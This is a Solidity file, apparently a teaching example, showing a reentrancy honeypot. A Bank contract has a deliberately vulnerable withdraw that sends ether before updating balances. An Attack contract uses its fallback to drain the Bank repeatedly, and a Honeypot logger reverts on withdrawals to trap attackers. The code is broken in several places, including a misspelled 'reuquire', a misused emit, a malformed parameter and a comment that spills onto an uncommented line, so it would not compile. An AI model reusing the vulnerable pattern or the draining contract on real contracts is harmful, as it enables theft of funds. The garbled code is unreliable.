// SPDX-License-Identifier: MIT
pragma solidity ^0.8.30;

//Honeypot
//Vulnerability = contract with reentrancy 

contract Bank{
	mapping(address=>uint256) public balances;
	Logger logger;

	constructor(Logger _logger) public{
		logger = Logger(_logger);
	}

	function deposit() public payable{
		balances[msg.sender] += msg.value;
		emit logger.log(msg.sender, msg.value, "Deposit");
	}

	function withdraw(uint256 _amount) public{
		require(_amount <= balances[msg.sender], "Insufficient funds");
		//Attacker may exploit reentrancy since the balances state variable is updated after malicious contract withdraws ether from this contract
		(bool sent, ) = msg.sender.call{value: _amount}("");
		reuquire(sent, "Failed to send ether");

		balances[msg.sender] -= _amount;
		logger.log(msg.sender, _amount, "Withdraw");
	}
}

contract Logger{
	event Log(address caller, uint256 amount, string action);

	function log(address _caller, uint256 _amount, string memory _action) public{
		emit Log(_caller, _amount, _action);
	}
}

//Honeypot
contract Honeypot{
	function log(address _caller, uint256 _amount, string memory _action) public{
		/*If hash comparison is true for both strings, log()fn throws an error capturing hackers who are exploiting reentrancy in Bank contract*/
		if(equal(_action, "Withdraw")){
			revert("It's a trap");
		}
	}
	//Check if the computed hashes for both strings are equal
	function equal(string memory _a, string memory_b) public returns(bool){
		return keccak256(abi.encode(_a)) == keccak256(abi.encode(_b));
	}
}

//Malicious contract used for reentrancy

contract Attack{
	Bank bank;
	uint256 AMOUNT = 1 ether;
	constructor(Bank _bank) public{
		bank = Bank(_bank);
	}
	fallback() external payable{
	//Using reentrancy, the triggered fallback function will continue withdrawing ether 
	from Bank Contract till the balance is zero
		if(address(bank).balance >= 1){
			bank.withdraw(AMOUNT);
		}
	}
	function attack() public payable{
		bank.deposit{value:AMOUNT}();
		bank.withdraw(AMOUNT);
	}
}